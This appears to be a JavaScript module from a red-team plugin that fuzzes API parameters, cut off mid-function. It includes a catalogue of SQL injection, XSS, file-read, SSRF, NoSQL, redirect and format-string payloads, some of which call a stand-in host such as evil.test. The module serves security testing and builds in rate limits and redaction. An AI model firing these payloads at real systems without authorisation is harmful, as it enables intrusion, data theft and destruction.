// API parameter fuzzing for the red-team plugin.
//
// One endpoint parameter is substituted at a time with a payload from a built-in
// catalogue (or an explicit list), a benign baseline is sent first, and every
// payload response is compared with that baseline. The module is deliberately
// total: expected failures come back as `{ ok:false, error, detail }` and a run
// that stops early still returns its bounded partial results.
//
// Safety properties, all enforced here even though the engine also scopes URLs:
//   - only http(s) URLs, never URL-embedded credentials;
//   - redirects are never followed (fetch `redirect: 'manual'`);
//   - one AbortController per request with a hard 15 s timeout and external
//     abort propagation;
//   - a token-bucket rate limit and a bounded worker pool;
//   - at most 2 MB of any response body is read and only a 4 KB excerpt is
//     retained for reflection/signature checks;
//   - Authorization/Cookie values and URL tokens are never returned, logged or
//     persisted; result URLs are redacted.
import { Buffer } from 'node:buffer';
import { truncateText } from './util.js';

const DEFAULT_CONCURRENCY = 3;
const MAX_CONCURRENCY = 8;
const DEFAULT_RATE_PER_SECOND = 10;
const MAX_RATE_PER_SECOND = 50;
const DEFAULT_MAX_REQUESTS = 100;
const MAX_REQUESTS = 200;
const DEFAULT_TIMEOUT_MS = 15_000;
const MAX_TIMEOUT_MS = 15_000;
const MIN_TIMEOUT_MS = 10;

const MAX_PAYLOADS = 200;
const MAX_PAYLOAD_LENGTH = 2_000;
const MAX_RESULTS = 200;
const MAX_ANOMALIES = 100;
const MAX_BODY_BYTES = 2 * 1024 * 1024;
const EXCERPT_BYTES = 4 * 1024;
// Reflection/error detection needs a larger sample than the 4 KB shown to the
// agent; real result pages often place the reflected value deep in the HTML.
const DETECT_BYTES = 128 * 1024;
const MAX_HEADERS = 50;
const MAX_HEADER_VALUE = 2_048;
const MAX_PARAMETER_LENGTH = 100;
const MAX_DETAIL_CHARS = 500;
const CONSECUTIVE_ERROR_LIMIT = 5;

const BASELINE_VALUE = 'dsh-baseline';
const JSON_CONTENT_TYPE = 'application/json';
const FORM_CONTENT_TYPE = 'application/x-www-form-urlencoded';
const DEFAULT_USER_AGENT = 'dsh-redteam-api-fuzz/1.0';

const LOCATIONS = new Set(['query', 'path', 'body', 'header']);
const HEADER_NAME_RE = /^[!#$%&'*+\-.^_`|~0-9A-Za-z]+$/;
const CONTROL_CHARS_RE = /[\u0000-\u001f\u007f]/;

const SENSITIVE_URL_PARAM_RE =
  /([?&](?:access_token|id_token|api_key|apikey|token|secret|password|passwd|auth|sessionid|session|sid|csrf|xsrf)=)[^&#\s"'<>]*/gi;
const SENSITIVE_HEADER_TEXT_RE =
  /\b(authorization|cookie|set-cookie|x-api-key|api-key|proxy-authorization)\b\s*[:=]\s*[^\s,;]+/gi;

/* ------------------------------- catalogue ------------------------------ */

const RAW_CATALOG = {
  sqli: [
    "'",
    "' OR '1'='1",
    '" OR "1"="1',
    "' OR 1=1--",
    "1' ORDER BY 1--",
    '1 UNION SELECT NULL--',
    "' UNION SELECT 1,2,3--",
    "'; WAITFOR DELAY '0:0:5'--",
    "' AND SLEEP(5)--",
    "1' AND (SELECT 1 FROM (SELECT SLEEP(5))a)--",
    "' OR 'x'='x",
    "admin'--",
    '1; DROP TABLE users--',
    "' HAVING 1=1--",
    "' OR EXISTS(SELECT * FROM users)--",
    "1' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
    "' OR 1=1#",
    '" OR ""="',
  ],
  xss: [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '"><script>alert(1)</script>',
    "'><svg onload=alert(1)>",
    'javascript:alert(1)',
    '<body onload=alert(1)>',
    '<iframe src=javascript:alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<a href=javascript:alert(1)>x</a>',
    '<input autofocus onfocus=alert(1)>',
    '{{7*7}}',
    '${alert(1)}',
    "<script>fetch('//evil.test')</script>",
    '<svg/onload=confirm(1)>',
    '" onmouseover="alert(1)',
    "';alert(1);//",
    '<math><mtext><script>alert(1)</script>',
    '<template><script>alert(1)</script>',
  ],
  lfi: [
    '../../../../etc/passwd',
    '....//....//etc/passwd',
    '..%2f..%2f..%2fetc%2fpasswd',
    '/etc/passwd',
    '/etc/passwd%00',
    '..\\..\\..\\windows\\win.ini',
    'php://filter/convert.base64-encode/resource=index.php',
    'file:///etc/passwd',
    '/proc/self/environ',
    '../../../../etc/shadow',
    '....\\....\\boot.ini',
    '/var/log/apache2/access.log',
    '..%252f..%252fetc%252fpasswd',
    '/etc/passwd%00.png',
    'C:\\Windows\\win.ini',
    '....//....//....//etc/passwd',
    '/proc/self/cmdline',
    '..%c0%af..%c0%afetc/passwd',
  ],
  ssrf: [
    'http://127.0.0.1/',
    'http://localhost/',
    'http://169.254.169.254/latest/meta-data/',
    'http://[::1]/',
    'http://0.0.0.0/',
    'http://127.0.0.1:22/',
    'file:///etc/passwd',
    'gopher://127.0.0.1:6379/_INFO',
    'dict://127.0.0.1:26379/info',
    'http://metadata.google.internal/computeMetadata/v1/',
    'http://169.254.169.254/latest/user-data',
    'http://10.0.0.1/',
    'http://192.168.1.1/',
    'http://127.1/',
    'http://0177.0.0.1/',
    'http://2130706433/',
    'ftp://127.0.0.1/',
    'http://localhost:8080/admin',
  ],
  nosql: [
    '{"$ne":null}',
    '{"$gt":""}',
    '{"$where":"1==1"}',
    "' || '1'=='1",
    '{"$regex":".*"}',
    '{"$exists":true}',
    '{"$in":["admin"]}',
    "admin' || 'a'=='a",
    '{"$or":[{},{}]}',
    '{"username":{"$ne":null}}',
    "'; return true; //",
    '{"$jsonSchema":{}}',
    '{"$expr":{"$eq":[1,1]}}',
    '{"$nin":[]}',
    '{"$not":{"$eq":"x"}}',
    "true, $where: '1 == 1'",
    '{"$comment":"x"}',
  ],
  redirect: [
    'https://evil.test/',
    '//evil.test/',
    '////evil.test/',
    '/\\evil.test',
    'https:evil.test',
    'http://evil.test/?x=',
    '\\\\evil.test',
    '/%2f%2fevil.test',
    '/%5cevil.test',
    'javascript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    '//evil.test/%2f..',
    'http://target.test@evil.test/',
    'https://evil.test#@target.test',
    '/redirect?url=https://evil.test/',
    'https://evil.test\\@target.test/',
    '///evil.test/%2F..',
    'http:%2f%2fevil.test',
  ],
  traversal: [
    '../',
    '../../',
    '../../../../../../',
    '..%2f',
    '..%5c',
    '%2e%2e%2f',
    '..%252f',
    '....//',
    '..\\',
    '%2e%2e%5c',
    '.././../',
    '..././',
    '..;/',
    '..%c0%af',
    '%252e%252e%252f',
    '../../../../etc/',
    '..%2f..%2f..%2f',
    '.%2e/',
  ],
  idor: [
    '1',
    '0',
    '-1',
    '2',
    '999999',
    '0001',
    '1.0',
    '1e0',
    '%00',
    '1 OR 1=1',
    'admin',
    '..;/1',
    '1%20',
    '+1',
    '0x1',
    '1*1',
    '1|1',
    'null',
  ],
  format: [
    '%s%s%s%s',
    '%n',
    '%x%x%x%x',
    '%p%p%p%p',
    '%{1000000}',
    '%1$s',
    '%99999999d',
    '${1000000}',
    '{0}',
    '{{7*7}}',
    '%.1000000f',
    '%s%n%d%p',
    '\u0000',
    '%08x.',
    '{user.__class__}',
    '${jndi:ldap://evil.test/a}',
    '%@',
    '%1$n',
    '%(1000000)d',
  ],
};

/** Deduplicating a catalogue keeps every payload exactly once. */
function uniquePayloads(list) {
  const seen = new Set();
  const out = [];
  for (const item of list) {
    if (typeof item !== 'string' || item.length === 0) continue;
    if (seen.has(item)) continue;
    seen.add(item);
    out.push(item);
  }
  return out;
}

const CATALOG = Object.freeze(
  Object.fromEntries(
    Object.entries(RAW_CATALOG).map(([name, list]) => [name, Object.freeze(uniquePayloads(list))]),
  ),
);

/* -------------------------------- helpers ------------------------------- */

function boundInt(value, fallback, min, max) {
  const number = Number(value);
  if (!Number.isFinite(number)) return fallback;
  return Math.min(max, Math.max(min, Math.floor(number)));
}

function redactUrlSecrets(value) {
  return String(value ?? '').replace(SENSITIVE_URL_PARAM_RE, '$1<redacted>');
}

function redactText(value) {
  const text = String(value ?? '').replace(SENSITIVE_HEADER_TEXT_RE, '$1=<redacted>');
  return truncateText(redactUrlSecrets(text).replace(/[\r\n\t]+/g, ' ').trim(), MAX_DETAIL_CHARS).text;
}

function abortError(message = 'aborted') {
  const error = new Error(message);
  error.code = 'aborted';
  return error;
}

function escapeRegExp(value) {
  return String(value).replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

function normalizeUrl(value) {
  const candidate = value instanceof URL ? value.href : value;
  if (typeof candidate !== 'string' || !candidate.trim()) {
    return { error: 'invalid-url', detail: 'a non-empty absolute URL is required' };
  }
  let parsed;
  try {
    parsed = new URL(candidate.trim());
  } catch {
    return { error: 'invalid-url', detail: 'URL is not a valid absolute URL' };
  }
  if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') {
    return {
      error: 'invalid-url',
      detail: `only http and https URLs are supported (got ${parsed.protocol || 'unknown'})`,
    };
  }
  if (parsed.username || parsed.password) {
    return { error: 'invalid-url', detail: 'URL must not contain embedded credentials' };
  }
  parsed.hash = '';
  return { url: parsed };
}

function normalizeMethod(value) {
  if (value === undefined || value === null || value === '') return 'GET';
  const method = String(value).trim().toUpperCase();
  if (!/^[A-Z]{1,16}$/.test(method)) return '';
  return method;
}

function normalizeParameter(value, location) {
  const parameter = String(value ?? '').trim();
  if (!parameter || parameter.length > MAX_PARAMETER_LENGTH || CONTROL_CHARS_RE.test(parameter)) {
    return { error: 'invalid-parameter', detail: 'a non-empty parameter name is required' };
  }
  if (location === 'header' && !HEADER_NAME_RE.test(parameter)) {
    return { error: 'invalid-parameter', detail: 'header name is not a valid HTTP token' };
  }
  return { parameter };
}

function normalizeHeaders(input) {
  const headers = {};
  if (!input || typeof input !== 'object' || Array.isArray(input)) return headers;
  let count = 0;
  for (const [rawName, rawValue] of Object.entries(input)) {
    if (count >= MAX_HEADERS) break;
    const name = String(rawName ?? '').trim();
    if (!HEADER_NAME_RE.test(name)) continue;
    if (rawValue === undefined || rawValue === null) continue;
    const value = String(rawValue).replace(/[\r\n]+/g, ' ').trim().slice(0, MAX_HEADER_VALUE);
    headers[name.toLowerCase()] = value;
    count += 1;
  }
  return headers;
}

function headerValue(headers, name) {
  return typeof headers?.[String(name).toLowerCase()] === 'string'
    ? headers[String(name).toLowerCase()]
    : '';
}

/* ------------------------------- payloads ------------------------------- */

function preparePayloads(items) {
  const seen = new Set();
  const list = [];
  for (const item of items) {
    if (typeof item !== 'string') continue;
    if (!item || item.trim() === '') continue;
    if (item.length > MAX_PAYLOAD_LENGTH) continue;
    if (seen.has(item)) continue;
    seen.add(item);
    if (list.length < MAX_PAYLOADS) list.push(item);
  }
  return { payloads: list, total: seen.size };
}

/**
 * Baseline first with a benign value, then the payloads. A body request on
 * GET/HEAD is promoted to POST because those methods cannot carry one.
 */
function createBodyPlan({ body, contentType, parameter }) {
  const declared = String(contentType ?? '').trim().toLowerCase();
  const isForm = declared.includes('x-www-form-urlencoded');
  const isJson = declared.includes('json');
  const headerless = declared === '';

  const formPlan = (template, type) => ({
    ok: true,
    kind: 'form',
    template,
    contentType: declared || type || FORM_CONTENT_TYPE,
  });
  const jsonPlan = (template) => ({
    ok: true,
    kind: 'json',
    template,
    contentType: declared || JSON_CONTENT_TYPE,
  });
  const invalid = (detail) => ({ ok: false, error: 'invalid-body', detail });

  if (body === undefined || body === null || body === '') {
    if (isForm) return formPlan(new URLSearchParams(), FORM_CONTENT_TYPE);
    if (headerless || isJson) return jsonPlan({});
    return invalid(`body location needs a JSON or form body (got ${declared})`);
  }

  if (typeof body === 'object') {
    if (Array.isArray(body)) return invalid('JSON body must be an object, not an array');
    if (isForm) {
      const params = new URLSearchParams();
      for (const [key, value] of Object.entries(body)) params.set(key, String(value ?? ''));
      return formPlan(params, FORM_CONTENT_TYPE);
    }
    if (isJson || headerless) return jsonPlan({ ...body });
    return invalid(`body location needs a JSON or form body (got ${declared})`);
  }

  const text = String(body);
  if (isForm || (headerless && !text.trim().startsWith('{') && text.includes('='))) {
    return formPlan(new URLSearchParams(text), FORM_CONTENT_TYPE);
  }
  if (isJson || (headerless && (text.trim().startsWith('{') || text.trim().startsWith('[')))) {
    let parsed;
    try {
      parsed = JSON.parse(text);
    } catch {
      return invalid('request body is not valid JSON');
    }
    if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed)) {
      return invalid('JSON body must be an object, not an array or primitive');
    }
    return jsonPlan(parsed);
  }
  return invalid('request body must be JSON or form-encoded to substitute a field');
}

function renderBody(plan, parameter, payload) {
  if (plan.kind === 'form') {
    const params = new URLSearchParams(plan.template);
    params.set(parameter, payload);
    return params.toString();
  }
  return JSON.stringify({ ...plan.template, [parameter]: payload });
}

/* ------------------------------- settings ------------------------------- */

function resolveSettings(config) {
  const bag =
    config && typeof config === 'object' && config.apiFuzz && typeof config.apiFuzz === 'object'
      ? config.apiFuzz
      : config && typeof config === 'object'
        ? config
        : {};
  const userAgent =
    typeof bag.userAgent === 'string' && bag.userAgent.trim()
      ? bag.userAgent.trim().slice(0, 200)
      : DEFAULT_USER_AGENT;
  return {
    concurrency: boundInt(bag.concurrency, DEFAULT_CONCURRENCY, 1, MAX_CONCURRENCY),
    ratePerSecond: boundInt(bag.ratePerSecond, DEFAULT_RATE_PER_SECOND, 1, MAX_RATE_PER_SECOND),
    maxRequests: boundInt(bag.maxRequests, DEFAULT_MAX_REQUESTS, 1, MAX_REQUESTS),
    timeoutMs: boundInt(bag.timeoutMs, DEFAULT_TIMEOUT_MS, MIN_TIMEOUT_MS, MAX_TIMEOUT_MS),
    userAgent,
    fetchImpl: typeof bag.fetchImpl === 'function' ? bag.fetchImpl : null,
  };
}

function normalizeInput(input, settings) {
  const raw = input && typeof input === 'object' ? input : {};
  const normalizedUrl = normalizeUrl(raw.url);
  if (normalizedUrl.error) {
    return { ok: false, error: normalizedUrl.error, detail: normalizedUrl.detail };
  }

  const method = normalizeMethod(raw.method);
  if (!method) {
    return { ok: false, error: 'invalid-method', detail: 'HTTP method is not a valid token' };
  }

  const location = String(raw.location ?? 'query').trim().toLowerCase();
  if (!LOCATIONS.has(location)) {
    return {
      ok: false,
      error: 'invalid-location',
      detail: 'location must be query, path, body or header',
    };
  }

  const parameterCheck = normalizeParameter(raw.parameter, location);
  if (parameterCheck.error) return { ok: false, ...parameterCheck };

  const headers = normalizeHeaders(raw.headers);
  const declaredContentType = String(raw.contentType ?? '').trim() || headerValue(headers, 'content-type');
  const requestMethod = location === 'body' && (method === 'GET' || method === 'HEAD') ? 'POST' : method;

  let bodyPlan = null;
  let passthroughBody;
  if (location === 'body') {
    const plan = createBodyPlan({
      body: raw.body,
      contentType: declaredContentType,
      parameter: parameterCheck.parameter,
    });
    if (!plan.ok) return plan;
    bodyPlan = plan;
    if (!headers['content-type']) headers['content-type'] = plan.contentType;
  } else if (raw.body !== undefined && raw.body !== null && requestMethod !== 'GET' && requestMethod !== 'HEAD') {
    if (typeof raw.body === 'object') {
      passthroughBody = JSON.stringify(raw.body);
      if (!headers['content-type']) headers['content-type'] = declaredContentType || JSON_CONTENT_TYPE;
    } else {
      passthroughBody = String(raw.body);
      if (!headers['content-type'] && declaredContentType) headers['content-type'] = declaredContentType;
    }
  }

  const explicit = Array.isArray(raw.payloads) && raw.payloads.length > 0 ? raw.payloads : null;
  let prepared;
  if (explicit) {
    prepared = preparePayloads(explicit);
  } else {
    const category = String(raw.category ?? 'sqli').trim().toLowerCase();
    if (!Object.prototype.hasOwnProperty.call(CATALOG, category)) {
      return {
        ok: false,
        error: 'unknown-category',
        detail: `unknown payload category: ${category.slice(0, 40)}`,
      };
    }
    prepared = { payloads: [...CATALOG[category]], total: CATALOG[category].length };
  }
  if (prepared.payloads.length === 0) {
    return { ok: false, error: 'no-payloads', detail: 'no usable payloads were selected' };
  }

  return {
    ok: true,
    url: normalizedUrl.url,
    baseUrl: redactUrlSecrets(normalizedUrl.url.href),
    method: requestMethod,
    location,
    parameter: parameterCheck.parameter,
    headers,
    bodyPlan,
    passthroughBody,
    payloads: prepared.payloads,
    payloadTotal: prepared.total,
    concurrency: boundInt(raw.concurrency, settings.concurrency, 1, MAX_CONCURRENCY),
    ratePerSecond: boundInt(raw.ratePerSecond, settings.ratePerSecond, 1, MAX_RATE_PER_SECOND),
    maxRequests: boundInt(raw.maxRequests, settings.maxRequests, 1, MAX_REQUESTS),
    timeoutMs: boundInt(raw.timeoutMs, settings.timeoutMs, MIN_TIMEOUT_MS, MAX_TIMEOUT_MS),
    baselineEnabled: raw.baseline !== false,
    stopOnError: raw.stopOnError !== false,
    userAgent: settings.userAgent,
    fetchImpl: settings.fetchImpl,
  };
}

/* ----------------------------- substitution ----------------------------- */

function applyPathPayload(url, parameter, payload) {
  const encoded = encodeURIComponent(payload);
  const literal = `{${parameter}}`;
  const encodedToken = encodeURIComponent(literal);
  let pathname = url.pathname;
  let replaced = false;

  if (pathname.includes(literal)) {
    pathname = pathname.split(literal).join(encoded);
    replaced = true;
  }
  const encodedRe = new RegExp(escapeRegExp(encodedToken), 'i');
  if (encodedRe.test(pathname)) {
    pathname = pathname.replace(new RegExp(escapeRegExp(encodedToken), 'gi'), () => encoded);
    replaced = true;
  }
  if (pathname.includes('FUZZ')) {
    pathname = pathname.split('FUZZ').join(encoded);
    replaced = true;
  }
  if (!replaced) {
    const base = pathname.endsWith('/') ? pathname.slice(0, -1) : pathname;
    pathname = `${base}/${encoded}`;
  }
  url.pathname = pathname || `/${encoded}`;
}

function buildRequest(plan, payload) {
  const url = new URL(plan.url.href);
  const headers = {
    'user-agent': plan.userAgent,
    accept: '*/*',
    ...plan.headers,
  };
  let body = plan.passthroughBody;

  if (plan.location === 'query') {
    url.searchParams.set(plan.parameter, payload);
  } else if (plan.location === 'path') {
    applyPathPayload(url, plan.parameter, payload);
  } else if (plan.location === 'header') {
    headers[plan.parameter.toLowerCase()] = payload;
  } else if (plan.location === 'body') {
    body = renderBody(plan.bodyPlan, plan.parameter, payload);
    if (!headers['content-type']) headers['content-type'] = plan.bodyPlan.contentType;
  }

  return { url, headers, body };
}

/* ------------------------------- transport ------------------------------ */

/** Reject as soon as a signal aborts, even when the wrapped promise ignores it. */
function withAbort(promise, signal) {
  if (!signal) return Promise.resolve(promise);
  if (signal.aborted) {
    Promise.resolve(promise).catch(() => {});
    return Promise.reject(abortError());
  }
  return new Promise((resolve, reject) => {
    let settled = false;
    const cleanup = () => {
      try {
        signal.removeEventListener?.('abort', onAbort);
      } catch {
        /* ignore */
      }
    };
    const onAbort = () => {
      if (settled) return;
      settled = true;
      cleanup();
      reject(abortError());
    };
    signal.addEventListener('abort', onAbort, { once: true });
    Promise.resolve(promise).then(
      value => {
        if (settled) return;
        settled = true;
        cleanup();
        resolve(value);
      },
      error => {
        if (settled) return;
        settled = true;
        cleanup();
        reject(error);
      },
    );
  });
}

function abortableSleep(milliseconds, signal) {
  return new Promise((resolve, reject) => {
    if (signal?.aborted) {
      reject(abortError());
      return;
    }
    let timer;
    const onAbort = () => {
      clearTimeout(timer);
      reject(abortError());
    };
    timer = setTimeout(() => {
      try {
        signal?.removeEventListener?.('abort', onAbort);
      } catch {
        /* ignore */
      }
      resolve();
    }, milliseconds);
    signal?.addEventListener?.('abort', onAbort, { once: true });
  });
}

/** Token bucket: capacity 1..10 tokens, refilled at ratePerSecond. */
function createRateLimiter(ratePerSecond) {
  const rate = Math.max(1, ratePerSecond);
  const capacity = Math.max(1, Math.min(10, rate));
  let tokens = capacity;
  let last = Date.now();

  return {
    async take(signal) {
      for (;;) {
        if (signal?.aborted) throw abortError();
        const now = Date.now();
        tokens = Math.min(capacity, tokens + (Math.max(0, now - last) / 1000) * rate);
        last = now;
        if (tokens >= 1) {
          tokens -= 1;
          return;
        }
        const waitMs = Math.max(1, Math.ceil(((1 - tokens) / rate) * 1000));
        await abortableSleep(waitMs, signal);
      }
    },
  };
}

function readBoundedBody(response, limit, excerptLimit) {
  return (async () => {
    if (!response || typeof response !== 'object') {
      return { bodyBytes: 0, excerpt: '', truncated: false };
    }

    if (response.body && typeof response.body.getReader === 'function') {
      const reader = response.body.getReader();
      const chunks = [];
      let size = 0;
      let truncated = false;
      try {
        for (;;) {
          const { done, value } = await reader.read();
          if (done) break;
          if (!value) continue;
          const chunk = Buffer.from(value);
          const room = limit - size;
          if (chunk.length >= room) {
            if (room > 0) chunks.push(chunk.subarray(0, room));
            size = limit;
            truncated = true;
            try {
              await reader.cancel();
            } catch {
              /* best effort */
            }
            break;
          }
          chunks.push(chunk);
          size += chunk.length;
          if (size >= limit) {
            truncated = true;
            try {
              await reader.cancel();
            } catch {
              /* best effort */
            }
            break;
          }
        }
      } finally {
        try {
          reader.releaseLock?.();
        } catch {
          /* ignore */
        }
      }
      const buffer = Buffer.concat(chunks);
      return {
        bodyBytes: size,
        excerpt: buffer.subarray(0, excerptLimit).toString('utf8'),
        truncated,
      };
    }

    if (typeof response.text === 'function') {
      const text = String((await response.text()) ?? '');
      const buffer = Buffer.from(text, 'utf8');
      const kept = buffer.subarray(0, limit);
      return {
        bodyBytes: kept.length,
        excerpt: kept.subarray(0, excerptLimit).toString('utf8'),
        truncated: buffer.length > limit,
      };
    }

    if (typeof response.arrayBuffer === 'function') {
      const buffer = Buffer.from(await response.arrayBuffer());
      const kept = buffer.subarray(0, limit);
      return {
        bodyBytes: kept.length,
        excerpt: kept.subarray(0, excerptLimit).toString('utf8'),
        truncated: buffer.length > limit,
      };
    }

    return { bodyBytes: 0, excerpt: '', truncated: false };
  })();
}

/* ------------------------------- analysis ------------------------------- */

const ERROR_SIGNATURES = [
  /SQL syntax|SQLSTATE|ORA-\d{4,5}|mysql_|PostgreSQL.{0,48}ERROR|unclosed quotation mark|quoted string not properly terminated|You have an error in your SQL/i,
  /Traceback \(most recent call last\)|\n\s+at\s+[\w.$<>]+(?:\(|:\d+|\s)/,
  /root:[^:\n]*:0:0:/,
  /syntax error/i,
  /\bWarning:\s/,
  /\bFatal error\b/i,
  /MongoError|MongoServerError/,
  /graphql/i,
];

function escapeHtml(value) {
  return String(value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function reflectsPayload(excerpt, payload) {
  if (!excerpt || !payload) return false;
  if (excerpt.includes(payload)) return true;
  const escaped = escapeHtml(payload);
  if (escaped !== payload && excerpt.includes(escaped)) return true;
  const jsonEscaped = JSON.stringify(payload).slice(1, -1);
  return jsonEscaped !== payload && excerpt.includes(jsonEscaped);
}

function hasErrorSignature(excerpt) {
  if (!excerpt) return false;
  return ERROR_SIGNATURES.some(regex => {
    regex.lastIndex = 0;
    return regex.test(excerpt);
  });
}

/* ---------------------------------- API -------------------------------- */

export function createApiFuzz({ config = {}, log, fetchImpl } = {}) {
  const settings = resolveSettings(config);
  const fetchFn =
    typeof fetchImpl === 'function'
      ? fetchImpl
      : typeof settings.fetchImpl === 'function'
        ? settings.fetchImpl
        : typeof globalThis.fetch === 'function'
          ? globalThis.fetch
          : null;

  const debug = (...args) => {
    if (log && typeof log.debug === 'function') log.debug('[redteam/api-fuzz]', ...args);
  };

  function catalog() {
    const categories = {};
    for (const [name, list] of Object.entries(CATALOG)) categories[name] = list.slice();
    return { categories };
  }

  async function performRequest(plan, request, signal) {
    const controller = new AbortController();
    let timedOut = false;
    const timer = setTimeout(() => {
      timedOut = true;
      try {
        controller.abort();
      } catch {
        /* ignore */
      }
    }, plan.timeoutMs);
    const onExternalAbort = () => {
      try {
        controller.abort();
      } catch {
        /* ignore */
      }
    };
    let listening = false;
    if (signal && typeof signal.addEventListener === 'function') {
      if (signal.aborted) {
        clearTimeout(timer);
        return { ok: false, error: 'aborted', detail: 'request aborted', durationMs: 0 };
      }
      signal.addEventListener('abort', onExternalAbort, { once: true });
      listening = true;
    }

    const started = Date.now();
    const failure = error => {
      const durationMs = Math.max(0, Date.now() - started);
      if (timedOut) {
        return { ok: false, error: 'timeout', detail: 'request timed out', durationMs };
      }
      if ((signal && signal.aborted) || error?.code === 'aborted') {
        return { ok: false, error: 'aborted', detail: 'request aborted', durationMs };
      }
      return {
        ok: false,
        error: 'network',
        detail: redactText(error?.message || 'network error'),
        durationMs,
      };
    };

    try {
      const init = {
        method: plan.method,
        headers: { ...request.headers },
        redirect: 'manual',
        signal: controller.signal,
      };
      if (request.body !== undefined) init.body = request.body;

      let response;
      try {
        response = await withAbort(
          Promise.resolve().then(() => plan.fetchImpl(request.url.href, init)),
          controller.signal,
        );
      } catch (error) {
        return failure(error);
      }

      let bounded;
      try {
        bounded = await withAbort(
          readBoundedBody(response, MAX_BODY_BYTES, DETECT_BYTES),
          controller.signal,
        );
      } catch (error) {
        return failure(error);
      }

      return {
        ok: true,
        status: Number.isFinite(Number(response?.status)) ? Number(response.status) : 0,
        length: bounded.bodyBytes,
        durationMs: Math.max(0, Date.now() - started),
        excerpt: bounded.excerpt,
        truncated: bounded.truncated,
      };
    } finally {
      clearTimeout(timer);
      if (listening) {
        try {
          signal.removeEventListener('abort', onExternalAbort);
        } catch {
          /* ignore */
        }
      }
    }
  }

  async function fuzz(input = {}, options = {}) {
    const startedAt = Date.now();
    const signal = options && typeof options === 'object' ? options.signal : undefined;
    if (signal && signal.aborted) {
      return {
        ok: false,
        baseUrl: '',
        error: 'aborted',
        detail: 'request aborted before fuzzing started',
      };
    }

    const plan = normalizeInput(input, settings);
    if (!plan.ok) {
      debug('input rejected', plan.error);
      return { ok: false, error: plan.error, detail: plan.detail };
    }
    if (typeof fetchFn !== 'function') {
      return {
        ok: false,
        baseUrl: plan.baseUrl,
        error: 'fetch-unavailable',
        detail: 'no fetch implementation is available',
      };
    }
    plan.fetchImpl = fetchFn;

    const limiter = createRateLimiter(plan.ratePerSecond);
    const results = [];
    const anomalies = [];
    const summary = { requests: 0, anomalies: 0, errors: 0, durationMs: 0, truncated: false };
    let requestsMade = 0;
    let errorCount = 0;
    let anomalyTotal = 0;
    let consecutiveErrors = 0;
    let baseline = null;
    let halt = '';

    const requestBudget = plan.maxRequests;
    const queueLimit = Math.min(
      MAX_RESULTS,
      plan.baselineEnabled ? Math.max(0, requestBudget - 1) : requestBudget,
    );
    const queue = plan.payloads.slice(0, queueLimit);
    let truncated = plan.payloadTotal > queue.length || plan.payloads.length > queue.length;

    const finalSummary = () => {
      summary.requests = requestsMade;
      summary.anomalies = anomalies.length;
      summary.errors = errorCount;
      summary.durationMs = Date.now() - startedAt;
      summary.truncated = Boolean(truncated || halt || anomalyTotal > anomalies.length);
      return summary;
    };
    const runtimeFailure = (error, detail) => ({
      ok: false,
      baseUrl: plan.baseUrl,
      error,
      detail: redactText(detail),
      summary: finalSummary(),
      anomalies,
      results,
    });

    if (plan.baselineEnabled) {
      try {
        await limiter.take(signal);
      } catch {
        halt = 'aborted';
        return runtimeFailure('aborted', `aborted after ${requestsMade} request(s)`);
      }
      let request;
      try {
        request = buildRequest(plan, BASELINE_VALUE);
      } catch {
        return runtimeFailure('invalid-request', 'baseline request could not be built');
      }
      const outcome = await performRequest(plan, request, signal);
      requestsMade += 1;
      if (!outcome.ok) {
        errorCount += 1;
        consecutiveErrors += 1;
        if (outcome.error === 'aborted') {
          halt = 'aborted';
          return runtimeFailure('aborted', `aborted after ${requestsMade} request(s)`);
        }
        debug('baseline failed', outcome.error);
        if (plan.stopOnError) {
          truncated = true;
          return runtimeFailure('baseline-failed', `baseline ${outcome.error}: ${outcome.detail}`);
        }
      } else {
        consecutiveErrors = 0;
        baseline = {
          status: outcome.status,
          length: outcome.length,
          durationMs: Math.max(1, outcome.durationMs),
        };
      }
    }

    let cursor = 0;
    const workerCount = Math.min(Math.max(1, plan.concurrency), Math.max(1, queue.length));

    const runOne = async payload => {
      if (halt) return;
      let request;
      try {
        request = buildRequest(plan, payload);
      } catch {
        // A payload that cannot be encoded is a result, not a transport stop.
        results.push({
          payload,
          url: plan.baseUrl,
          method: plan.method,
          status: 0,
          length: 0,
          durationMs: 0,
          error: 'invalid-request',
        });
        return;
      }
      try {
        await limiter.take(signal);
      } catch {
        halt = 'aborted';
        return;
      }
      if (halt) return;
      const outcome = await performRequest(plan, request, signal);
      requestsMade += 1;

      if (!outcome.ok) {
        if (outcome.error === 'aborted') {
          halt = 'aborted';
          return;
        }
        errorCount += 1;
        consecutiveErrors += 1;
        results.push({
          payload,
          url: redactUrlSecrets(request.url.href),
          method: plan.method,
          status: 0,
          length: 0,
          durationMs: outcome.durationMs,
          error: outcome.error,
        });
        if (plan.stopOnError && consecutiveErrors >= CONSECUTIVE_ERROR_LIMIT) {
          halt = 'too-many-errors';
        }
        return;
      }

      consecutiveErrors = 0;
      results.push({
        payload,
        url: redactUrlSecrets(request.url.href),
        method: plan.method,
        status: outcome.status,
        length: outcome.length,
        durationMs: outcome.durationMs,
      });

      const reasons = [];
      if (baseline && outcome.status !== baseline.status) reasons.push('status-change');
      if (
        baseline &&
        Math.abs(outcome.length - baseline.length) > Math.max(50, baseline.length * 0.1)
      ) {
        reasons.push('length-delta');
      }
      if (baseline && baseline.durationMs >= 5 && outcome.durationMs > Math.max(baseline.durationMs * 2, baseline.durationMs + 100)) reasons.push('duration');
      const reflected = reflectsPayload(outcome.excerpt, payload);
      if (reflected) reasons.push('reflection');
      if (hasErrorSignature(outcome.excerpt)) reasons.push('error-signature');
      if (reasons.length === 0) return;

      anomalyTotal += 1;
      if (anomalies.length >= MAX_ANOMALIES) {
        truncated = true;
        return;
      }
      anomalies.push({
        parameter: plan.parameter,
        payload,
        status: outcome.status,
        length: outcome.length,
        durationMs: outcome.durationMs,
        reason: reasons.join(','),
        reflected,
      });
    };

    const workers = Array.from({ length: workerCount }, async () => {
      for (;;) {
        if (halt) return;
        if (signal && signal.aborted) {
          halt = 'aborted';
          return;
        }
        const index = cursor;
        cursor += 1;
        if (index >= queue.length) return;
